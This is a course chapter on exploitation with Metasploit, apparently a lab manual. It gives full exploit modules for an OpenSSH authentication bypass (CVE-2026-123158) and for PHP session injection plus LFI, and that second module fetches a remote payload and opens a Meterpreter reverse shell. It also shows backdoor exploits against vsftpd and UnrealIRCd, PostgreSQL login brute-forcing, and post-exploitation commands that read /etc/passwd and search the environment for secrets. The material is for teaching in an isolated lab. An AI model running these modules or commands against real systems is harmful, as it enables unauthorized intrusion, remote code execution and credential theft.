<a name="exploitation-and-post-exploitation"></a>
# Exploitation and Post Exploitation


<a name="metasploit-framework"></a>
## Metasploit Framework

The Metasploit Project is an open-source project that provides a public resource for researching security vulnerabilities and developing code that allows a network administrator to hack into their own network, identify security risks, and document which vulnerabilities need to be addressed first. The Metasploit Project's best-known creation is the Metasploit Framework, which is a software platform for developing, testing, and executing exploits. It can be used to create security testing tools and exploit modules, and also as a penetration testing system.

msfconsole is probably the most popular interface for the Metasploit Framework (MSF). It provides a centralized, all-in-one console and allows efficient access to virtually all options available in MSF, and can be launched with the msfconsole command. The main components of MSF are exploits, which are pieces of code written to take advantage of specific vulnerabilities, and can be active, meaning they will exploit a specific host, run to completion, and then exit, or passive, which wait for hosts and exploit them as they connect.


<a name="sshole"></a>
## SSHole

* **Note:** This vulnerability was prepared during my class by my students, [Ivyson Lucas](https://github.com/ivysonnn) and [Geraldo Lucas](https://github.com/gllucass).

 
SSHole (CVE-2026-123158) is a critical authentication bypass vulnerability
affecting OpenSSH when running on systems that use musl libc (such as Alpine Linux)
compiled without PAM (Pluggable Authentication Modules). The vulnerability stems from improper error handling within the system's `crypt()`
function when processing overlong inputs (specifically passwords between 257 and
1024 characters). When an input exceeds the expected length, `crypt()` encounters an
error and incorrectly returns `*` (a disabled/invalid password hash indicator) instead
of failing safely. You can find more about sshole [here](https://sshhole.com/).

In this exercise, Metasploit will be used to gain access to Alice's shell by exploring SSHole.

```python
#!/usr/bin/python

import os
from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel

def topology():
    "Create a network."
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    alice1 = net.addDocker('alice', dimage="ramonfontes/sshhole", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                           mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                         volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                         environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                         mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, alice1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    alice1.cmd("echo '10.200.0.1 alice' > /etc/hosts && /usr/sbin/sshd -D -e &")
    alice1.cmd("echo 'bob i love you' > /love_letter.txt")
    makeTerm(chuck1, cmd="bash")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

Running the code above launches Alpine Linux with a vulnerable version of OpenSSH on Alice.

Then, scan the SSH service from the Chuck's terminal.

```
chuck# nmap -sV -p 22 10.200.0.1
```

We confirm that Alice is running OpenSSH 10.6 and that's possibly a vulnerable version.
This is because version 10.6 has two distinct releases: 10.6p1(vulnerable) and 10.6p2(fixed).

```ruby
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework

require 'net/ssh'
require 'stringio'

class FakeTerminal < StringIO
  def noecho
    yield self
  end
  def echo=(val); end
  def raw; yield self; end
  def tty?; true; end
end

class MetasploitModule < Msf::Exploit::Remote
  Rank = ExcellentRanking

  include Msf::Exploit::Remote::Tcp
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenSSH *SSHole Authentication Bypass Exploit (CVE-2026-123158)',
        'Description'    => %q{
          This module exploits CVE-2026-123158 (*SSHole), an authentication bypass
          vulnerability in OpenSSH running on musl libc (e.g., Alpine Linux) without PAM,
          caused by incorrect error handling in crypt() for overlong inputs.
          It bypasses authentication via sequential overlong password attempts in the same
          TCP session and executes a custom command retrieved from the datastore.
        },
        'Author'         => [
          'Ivyson Lucas <ivysonlucas27@hotmail.com>',
          'Geraldo Lucas <geraldolucas10@gmail.com>'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE',  '2026-123158'],
          ['URL',  'https://sshhole.com']
        ],
        'DisclosureDate' => '2026-11-05',
        'Targets'        => [
          [ 'Alpine Linux / Musl Libc Target', { 'Platform' => %w[unix linux], 'Arch' => ARCH_CMD } ]
        ],
        'DefaultAction'  => 'Command'
      )
    )

    register_options([
      Opt::RPORT(22),
      OptString.new('USERNAME',     [true, 'Target username to exploit', 'root']),
      OptString.new('CMD',          [true, 'Command to execute on the target', 'id && uname -a']),
      OptInt.new('PASSWORD_LEN',    [true, 'Length of overlong password to send', 300]),
      OptFloat.new('TIMEOUT',       [true, 'SSH connection timeout in seconds', 10])
    ])
  end

  def open(host, port, _connection_options = nil)
    Rex::Socket::Tcp.create(
      'PeerHost' => host,
      'PeerPort' => port,
      'Proxies'  => datastore['Proxies'],
      'Context'  => { 'Msf' => framework, 'MsfExploit' => self }
    )
  end

  def exploit
    ip          = datastore['RHOSTS']
    username    = datastore['USERNAME']
    pass_length = datastore['PASSWORD_LEN']
    timeout     = datastore['TIMEOUT']
    port        = datastore['RPORT']
    target_cmd  = datastore['CMD']

    unless pass_length.between?(257, 1024)
      fail_with(Failure::BadConfig, "PASSWORD_LEN must be between 257 and 1024 (got #{pass_length})")
    end

    overlong_pass = 'A' * pass_length

    print_status("#{ip}:#{port} - Attempting CVE-2026-123158 authentication bypass for user '#{username}'...")

    ssh = nil
    begin
      orig_stdin = $stdin
      $stdin = FakeTerminal.new("#{overlong_pass}\n#{overlong_pass}\n")

      ssh = Net::SSH.start(
        ip,
        username,
        password:                   overlong_pass,
        port:                       port,
        timeout:                    timeout,
        auth_methods:               ['password'],
        number_of_password_prompts: 2,
        verify_host_key:            :never,
        proxy:                      self
      )

    rescue Net::SSH::AuthenticationFailed
      fail_with(Failure::NoAccess, "#{ip}:#{port} - Authentication failed / Target not vulnerable.")
    rescue Net::SSH::ConnectionTimeout, Errno::ECONNREFUSED, Errno::ETIMEDOUT => e
      fail_with(Failure::Unreachable, "#{ip}:#{port} - Connection error: #{e.message}")
    rescue StandardError => e
      fail_with(Failure::Unknown, "#{ip}:#{port} - Unexpected error: #{e.class} #{e.message}")
    ensure
      $stdin = orig_stdin if defined?(orig_stdin)
    end

    if ssh
      print_good("#{ip}:#{port} - EXPLOIT SUCCESSFUL! Authentication bypassed for '#{username}' (CVE-2026-123158)")

      report_vuln(
        host:        ip,
        port:        port,
        proto:       'tcp',
        name:        'CVE-2026-123158 *SSHole OpenSSH Authentication Bypass',
        info:        "Successfully bypassed authentication as '#{username}' using a #{pass_length}-char password.",
        refs:        references
      )

      print_status("#{ip}:#{port} - Executing command from datastore: '#{target_cmd}'...")

      ssh.open_channel do |channel|
        channel.exec("#{target_cmd}\n") do |ch, success|
          unless success
            print_error("Could not execute command channel.")
            return
          end

          ch.on_data do |c, data|
            print data
            $stdout.flush
          end

          ch.on_extended_data do |c, type, data|
            print data
            $stdout.flush
          end
        end
      end

      ssh.loop
    else
      fail_with(Failure::NotVulnerable, "#{ip}:#{port} - Target not vulnerable.")
    end
  end
end
```
Copy the script above, create a file as `sshhole.rb`, and paste it inside.

```
chuck# nano sshhole.rb
chuck# cp sshhole.rb opt/metasploit-framework/embedded/framework/modules/exploits/linux/ssh/
```

Then, we start msfconsole and configure the exploit:

```
chuck# msfconsole
chuck-msf > use exploits/linux/ssh/sshhole
chuck-msf exploit(linux/ssh/sshhole) > set RHOSTS 10.200.0.1
chuck-msf exploit(linux/ssh/sshhole) > set USERNAME root
chuck-msf exploit(linux/ssh/sshhole) > set CMD cat /love_letter.txt
chuck-msf exploit(linux/ssh/sshhole) > exploit
```

If all goes right it will print `bob i love you`.

The CMD option accepts any Linux command you would like to run.

Keep in mind that once Chuck authenticates, his working directory is /home/alice, so consider this path when running different commands.


<a name="php2shell"></a>
## PHP2Shell

* **Note:** This vulnerability was prepared during my class by my students, [Kauã do Vale](https://github.com/DevlTz) and [Yasmin Giordano Santos](https://github.com/minkyzecapagods).

PHP is one of the most widely used server-side scripting languages on the web, powering a large share of dynamic web applications in production. The vulnerability tracked as CVE-2026-109618, dubbed PHP2Shell, is officially described as an Out-of-Memory (OOM) corruption flaw in the Zend Engine, affecting PHP versions prior to 8.2.35 as well as end-of-life branches (7.x and 8.1).

This documents the exploitation of Chain A associated with this mechanism: a Session File Injection technique combined with Local File Inclusion (LFI), publicly documented by Qi Deng. The objective is to demonstrate how combining the session.upload_progress mechanism with an unsanitized file inclusion parameter enables unauthenticated Remote Code Execution (RCE).

In the proposed scenario, Chuck (the attacker) uses a custom Metasploit Framework module adapted from a public Proof of Concept (PoC) to inject a payload into a PHP session file and subsequently trigger its inclusion via the LFI vulnerability in the application hosted by Alice (the target).

In this exercise, Metasploit will be used to gain access to Alice's shell by exploring SSHole.

```python
#!/usr/bin/python

import os
from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel

def topology():
    "Create a network."
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    alice1 = net.addDocker('alice', dimage="ramonfontes/php2shell", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                           mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                         volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                         environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                         mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, alice1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    alice1.cmd("echo '10.200.0.1 alice' >> /etc/hosts")
    alice1.cmd("service apache2 start")
    makeTerm(chuck1, cmd="bash")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

Once the script above is executed, the topology will be active and a terminal for the chuck node will open automatically.

From Chuck's terminal, the first step is to identify which services are running on Alice. We will use Nmap to perform a service version scan:

```
chuck# nmap -sV 10.200.0.1

Starting Nmap 7.95 ( https://nmap.org )
Nmap scan report for alice (10.200.0.1)
Host is up (0.00022s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.62 ((Debian))

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.42 seconds
```

Nmap confirmed an Apache 2.4.62 server listening on port 80. However, it does not natively expose the PHP version. To retrieve this information, we can inspect the application's HTTP headers:

```
chuck# curl -sI http://10.200.0.1/

HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 00:54:01 GMT
Server: Apache/2.4.62 (Debian)
X-Powered-By: PHP/8.2.34
Set-Cookie: PHPSESSID=0be4809859767f3477469e57281bcc20; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=UTF-8
```

This confirms that an HTTP service is running on port 80 with Apache 2.4.62 and PHP 8.2.34—the attack vector used in this lab—showing that the target is vulnerable to CVE-2026-109618.


```ruby
class MetasploitModule < Msf::Exploit::Remote
  Rank = ExcellentRanking

  include Msf::Exploit::Remote::HttpClient
  include Msf::Exploit::Remote::HttpServer::HTML

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'PHP2Shell CVE-2026-109618 Chain A (Session Injection + LFI)',
      'Description'    => %q{
        This module exploits a pre-auth RCE in PHP (CVE-2026-109618) by injecting
        PHP code into a session file via the session.upload_progress mechanism
        and then including it through a Local File Inclusion (LFI) vulnerability.
        Based on the Chain A PoC by Qi Deng (ikow).
      },
      'Author'         => [ 'Kauã do Vale', 'Yasmin Giordano', 'Qi Deng (ikow)' ],
      'License'        => MSF_LICENSE,
      'References'     =>
        [
          [ 'CVE', '2026-109618' ],
          [ 'URL', 'https://github.com/ikow/php2shell-poc' ]
        ],
      'Platform'       => 'php',
      'Arch'           => ARCH_PHP,
      'Targets'        => [ [ 'Universal PHP', {} ] ],
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-10-21',
      'Notes'          => { 'Stability' => [ CRASH_SAFE ], 'SideEffects' => [ IOC_IN_LOGS ] },

# --- Payload stageless e extensão stdapi ---
      'DefaultOptions' => {
        'PAYLOAD'    => 'php/meterpreter_reverse_tcp', # Stageless (sem a barra após meterpreter)
        'EXTENSIONS' => 'stdapi'                       # Força o carregamento da extensão básica
      }
    ))

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to the PHP application', '/']),
        OptString.new('INJECT_PATH', [true, 'The endpoint that accepts file uploads', '/index.php']),
        OptString.new('LFI_PATH', [true, 'The endpoint vulnerable to LFI', '/index.php']),
        OptString.new('LFI_PARAM', [true, 'The parameter name used for LFI', 'page']),
        OptString.new('SESSION_PATH', [true, 'Server path to session files', '/var/lib/php/sessions']),
        OptInt.new('ATTEMPTS', [true, 'Number of exploitation attempts', 1])
      ])
  end

  def check
    res = send_request_cgi({ 'method' => 'GET', 'uri' => normalize_uri(target_uri.path, datastore['INJECT_PATH']) })
    return CheckCode::Detected if res && res.code == 200
    CheckCode::Safe
  end

  def on_request_uri(cli, request)
    if request.uri.ends_with?('.php')
      # Embala o payload para garantir execução via eval no alvo
      send_response(cli, "<?php #{payload.encoded} ?>", { 'Content-Type' => 'text/plain' })
    else
      send_not_found(cli)
    end
  end

  def exploit
    start_service({'Uri' => { 'Path' => '/' }})
    print_status("HTTP server started on #{datastore['SRVHOST']}:#{datastore['SRVPORT']}")

    payload_url = "http://#{datastore['LHOST']}:#{datastore['SRVPORT']}/payload.php"

    datastore['ATTEMPTS'].times do |attempt|
      print_status("Attempt #{attempt + 1} of #{datastore['ATTEMPTS']}")
      sid = "exploit" + Rex::Text.rand_text_alphanumeric(20)
      session_file = "#{datastore['SESSION_PATH']}/sess_#{sid}"

      php_code = "<?php $c=file_get_contents('#{payload_url}'); eval('?>'.$c); ?>"
      print_status("Injecting payload URL: #{payload_url}")

      boundary = "----WebKitFormBoundary" + Rex::Text.rand_text_alphanumeric(16)
      body = ""
      body << "--#{boundary}\r\n"
      body << "Content-Disposition: form-data; name=\"PHPSESSID\"\r\n\r\n#{sid}\r\n"
      body << "--#{boundary}\r\n"
      body << "Content-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n"
      body << "--#{boundary}\r\n"
      body << "Content-Disposition: form-data; name=\"f\"; filename=\"#{php_code}\"\r\n\r\nZ\r\n"
      body << "--#{boundary}--\r\n"

      send_request_cgi({
        'method' => 'POST', 'uri' => normalize_uri(target_uri.path, datastore['INJECT_PATH']),
        'ctype' => "multipart/form-data; boundary=#{boundary}", 'data' => body, 'cookie' => "PHPSESSID=#{sid}"
      })

      sleep(0.5)

      lfi_uri = normalize_uri(target_uri.path, datastore['LFI_PATH'])
      print_status("Triggering LFI: #{session_file}")

      res_lfi = send_request_cgi({
        'method' => 'GET', 'uri' => lfi_uri,
        'vars_get' => { datastore['LFI_PARAM'] => session_file }, 'cookie' => "PHPSESSID=#{sid}"
      })

      # --- Verifica se a sessão está REALMENTE ativa e interativa ---
      sleep(1) # Dá 1 segundo para o Meterpreter negociar a conexão
      if framework.sessions.values.any? { |s| s.respond_to?(:interactive) && s.interactive? }
        print_good("Sessão Meterpreter ativa estabelecida com sucesso!")
        break
      elsif res_lfi && res_lfi.code == 200
        print_warning("LFI retornou 200, mas a sessão ainda não está ativa. Tentando novamente...")
      end
    end
  end
end                           
```

Copy the script above, create a file as `php2shell_chain_a_session_lfi.rb`, and paste it inside.

```
chuck# nano php2shell_chain_a_session_lfi.rb
chuck# cp php2shell_chain_a_session_lfi.rb opt/metasploit-framework/embedded/framework/modules/exploits/multi/http/
```


The `exploit/multi/http/php2shell_chain_a_session_lfi` module directly exploits an LFI vulnerability in `index.php` by leveraging the `session.upload_progress` mechanism to inject a PHP payload into a session file, subsequently forcing its inclusion via the vulnerable `page` parameter. The `php/meterpreter_reverse_tcp` (stageless) payload is automatically configured by the module, with the `stdapi` extension loaded to ensure session stability. 

In Chuck's terminal, start Metasploit in quiet mode and configure the exploit::

```
chuck# msfconsole -q

msf6 > use exploit/multi/http/php2shell_chain_a_session_lfi
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > set RHOSTS 10.200.0.1
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > set LHOST 10.200.0.2
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > set SRVHOST 10.200.0.2
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > set SRVPORT 8080
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > run


[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.

[*] Started reverse TCP handler on 10.200.0.2:4444
[*] Using URL: http://10.200.0.2:8080/
[*] HTTP server started on 0.0.0.0:8080
[*] Attempt 1 of 1
[*] Injecting payload URL: http://10.200.0.2:8080/payload.php
[*] Triggering LFI: /var/lib/php/sessions/sess_exploittwIkyPirXoanU7KRKBGlf
[*] Meterpreter session 1 opened (10.200.0.2:4444 -> 10.200.0.1:55052) at 2026-11-19 00:20:05 +0000
[*] Server stopped.
```

The sequence of logs demonstrates that the TCP handler was started, the payload was injected into the target's session file, the LFI was triggered, and the Meterpreter session was successfully established.

Right now, interact with the open Meterpreter session to validate the access obtained and the characteristics of the compromised environment:

```
msf6 exploit(multi/http/php2shell_chain_a_session_lfi) > sessions -i 1
[*] Starting interaction with 1...

meterpreter > getuid
Server username: www-data

meterpreter > sysinfo
Computer        : alice
OS              : Linux alice 6.11.0-17-generic #17~24.04.2-Ubuntu SMP PREEMPT_DYNAMIC x86_64
Architecture    : x64
Meterpreter     : php/linux
```

From an interactive shell within the session, perform the following checks:

```
meterpreter > shell
Process 71 created.
Channel 0 created.
```

1. Reading of sensitive system files:

```
cat /etc/passwd

root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

2. Exfiltration of the application source code (confirming access to the webroot):

```
head -n 5 /var/www/html/index.php

<?php
session_start();
$page = isset($_GET['page']) ? $_GET['page'] : 'home';
$content = "";
```

3. Searching for credentials in environment variables:

``` 
env | grep -i -E "pass|secret|key"

(Sem retorno - ambiente sem credenciais expostas neste laboratório; técnica válida em ambientes reais)
```

4. Checking write capability on the file system:

```
echo "PWNED by Kauã e Yasmin - CVE-2026-109618" > /tmp/pwned.txt
cat /tmp/pwned.txt

PWNED by Kauã e Yasmin - CVE-2026-109618
```

5. Exit the shell and return to Meterpreter:

```
exit
```

<a name="backdoors"></a>
## Backdoors

Backdoors are specific types of Trojans that allow access to and remote control of an infected system. A backdoor is a means of accessing a computer system or encrypted data that bypasses the system's usual security mechanisms. A developer can create a backdoor so that an application or operating system can be accessed for troubleshooting or other purposes. However, attackers often use backdoors to detect flaws and exploit systems. In some cases, a worm or virus is designed to exploit a backdoor created in a previous attack.

In this exercise, Metasploit will be used to gain access to Alice's shell from a backdoor.

```
#!/usr/bin/python

'''@author: Ramon Fontes
   @email: ramon.fontes@imd.ufrn.br'''

import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    "Create a network."
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    alice1 = net.addDocker('alice', dimage="ramonfontes/vulnerable", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                           mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                         volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                         environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                         mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, alice1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    alice1.cmd("echo \'10.200.0.1 alice\' > /etc/hosts && unrealircd")
    makeTerm(alice1, cmd="bash -c 'services.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```


Running the above code will launch a series of services from Alice that should be identified as vulnerable.

Then, scan these services from Chuck.

```
chuck# nmap 10.200.0.1
Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-31 00:13 GMT
Nmap scan report for 10.200.0.1
Host is up (0.000011s latency).
Not shown: 981 closed ports
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
23/tcp   open  telnet
25/tcp   open  smtp
80/tcp   open  http
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
512/tcp  open  exec
513/tcp  open  login
514/tcp  open  shell
1099/tcp open  rmiregistry
1524/tcp open  ingreslock
2121/tcp open  ccproxy-ftp
3306/tcp open  mysql
5432/tcp open  postgresql
6667/tcp open  irc
8009/tcp open  ajp13
8180/tcp open  unknown
MAC Address: 5A:3E:C9:7B:EE:31 (Unknown)
```

vsftpd, a popular FTP server, is running on port 21. This particular version contains a backdoor inserted into the source code by an unknown attacker. The backdoor was identified and removed, but not before several people downloaded it. If a username ending in the smiley face is sent, the backdoor version will open a shell listening on port 6200. We can demonstrate this with telnet or use the Metasploit Framework module to automatically exploit it:

**Note**: The input data below “user backdoored:)” and “pass invalid” are manual entries.

```
chuck# telnet 10.200.0.1 21
Trying 10.200.0.1...
Connected to 10.200.0.1.
Escape character is '^]'.
220 (vsFTPd 2.3.4)
user backdoored:)
331 Please specify the password.
pass invalid
^]
telnet> quit
Connection closed.
                       
chuck# telnet 10.200.0.1 6200
Trying 10.200.0.1...
Connected to 10.200.0.1.
Escape character is '^]'.
```

In the terminal above, you can exploit the vulnerability in Alice by starting to view Alice's files. For example, try running the ls command; and others available on Linux.

The UnreaIRCD IRC daemon is running on port 6667. This version contains a backdoor that went unnoticed for months—triggered by sending the letters "AB" followed by a system command to the server on any listening port. Metasploit has a module to exploit this to obtain an interactive shell, as shown below.

```
chuck# msfconsole
chuck-msf > use exploit/unix/irc/unreal_ircd_3281_backdoor
chuck-msf  exploit(unreal_ircd_3281_backdoor) > set RHOST 10.200.0.1
chuck-msf  exploit(unreal_ircd_3281_backdoor) > set LHOST 10.200.0.2
chuck-msf  exploit(unreal_ircd_3281_backdoor) > set payload payload/cmd/unix/reverse
chuck-msf  exploit(unreal_ircd_3281_backdoor) > exploit

[*] Started reverse TCP double handler on 10.200.0.2:4444 
[*] 10.200.0.1:6667 - Connected to 10.200.0.1:6667...
    :irc.Metasploitable.LAN NOTICE AUTH :*** Looking up your hostname...
    :irc.Metasploitable.LAN NOTICE AUTH :*** Couldn't resolve your hostname; using your IP address instead
[*] 10.200.0.1:6667 - Sending backdoor command...
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command: echo 1kDD8bOZau1U2CMw;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] Reading from socket B
[*] B: "1kDD8bOZau1U2CMw\r\n"
[*] Matching...
[*] A is input...
[*] Command shell session 1 opened (10.200.0.2:4444 -> 10.200.0.1:33638) at 2022-05-31 00:11:50 +0000
```

From this point on, just as with the Telnet example on port 21, where you could access Alice's files, here you can also view files in the same way by issuing Linux commands.

More details about the vulnerability found in UnreaIRCD can be found at https://www.cvedetails.com/cve/CVE-2010-2075/.


<a name="extracting-database-information"></a>
## Extracting Database Information

The Metasploit Framework provides backend database support for PostgreSQL. The database stores information such as host data and exploit results.


In this exercise, Metasploit will be used to access Alice's database. Consider running the code below and opening a terminal for Chuck.

```
#!/usr/bin/python

'''@author: Ramon Fontes
   @email: ramon.fontes@imd.ufrn.br'''

import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    "Create a network."
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    alice1 = net.addDocker('alice', dimage="ramonfontes/vulnerable", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                           mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                         volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                         environment={'DISPLAY':":{}".format(DISPLAY_ID)}, 
                         mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, alice1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    alice1.cmd("echo \'10.200.0.1 alice\' > /etc/hosts")
    makeTerm(alice1, cmd="bash -c 'services.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

After starting the above code, we need to determine if the PostgreSQL service is running on the target. To do this, we can run an Nmap scan on port 5432, which is typically the default port for PostgreSQL. Use the -p flag to specify the port and -sV to enable version detection:

```
chuck# nmap -sV 10.200.0.1 -p 5432
Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-31 12:01 GMT
Stats: 0:00:00 elapsed; 0 hosts completed (0 up), 1 undergoing ARP Ping Scan
ARP Ping Scan Timing: About 100.00% done; ETC: 12:01 (0:00:00 remaining)
Nmap scan report for 10.200.0.1
Host is up (0.00033s latency).

PORT     STATE SERVICE    VERSION
5432/tcp open  postgresql PostgreSQL DB 8.3.0 - 8.3.7
MAC Address: 8A:43:62:F9:FA:76 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.56 seconds
```

We can see that the PostgreSQL service is open on the target and running versions 8.3.0–8.3.7.

Now, Chuck uses the search function to search for PostgreSQL-related modules:

```
chuck# msfconsole
chuck-msf > search postgre
```

The first one we'll cover will give us some information about the running version. It never hurts to double-check, as certain exploits will only work for certain versions. Therefore, load the module as follows:

```
chuck-msf > use auxiliary/scanner/postgres/postgres_version
chuck-msf > auxiliary(scanner/postgres/postgres_version) > set rhosts 10.200.0.1
chuck-msf > auxiliary(scanner/postgres/postgres_version) > run

[*] 10.200.0.1:5432 Postgres - Version PostgreSQL 8.3.1 on i486-pc-linux-gnu, compiled by GCC cc (GCC) 4.2.3 (Ubuntu 4.2.3-2ubuntu4) (Post-Auth)
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

And we can see that the version number is 8.3.1, which is a bit more specific than what Nmap returned.

The next module we'll look at will attempt to force a login to the PostgreSQL database using a list of default usernames and passwords. Load it as follows:

```
chuck-msf > use auxiliary/scanner/postgres/postgres_login
chuck-msf > auxiliary(scanner/postgres/postgres_login) > set rhosts 10.200.0.1
chuck-msf > auxiliary(scanner/postgres/postgres_login) > run

[!] No active DB -- Credential data will not be saved!
[-] 10.200.0.1:5432 - LOGIN FAILED: :@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: :tiger@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: :postgres@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: :password@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: :admin@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: postgres:@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: postgres:tiger@template1 (Incorrect: Invalid username or password)
[+] 10.200.0.1:5432 - Login Successful: postgres:postgres@template1
[-] 10.200.0.1:5432 - LOGIN FAILED: scott:@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: scott:tiger@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: scott:postgres@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: scott:password@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: scott:admin@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:tiger@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:postgres@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:password@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:admin@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:admin@template1 (Incorrect: Invalid username or password)
[-] 10.200.0.1:5432 - LOGIN FAILED: admin:password@template1 (Incorrect: Invalid username or password)
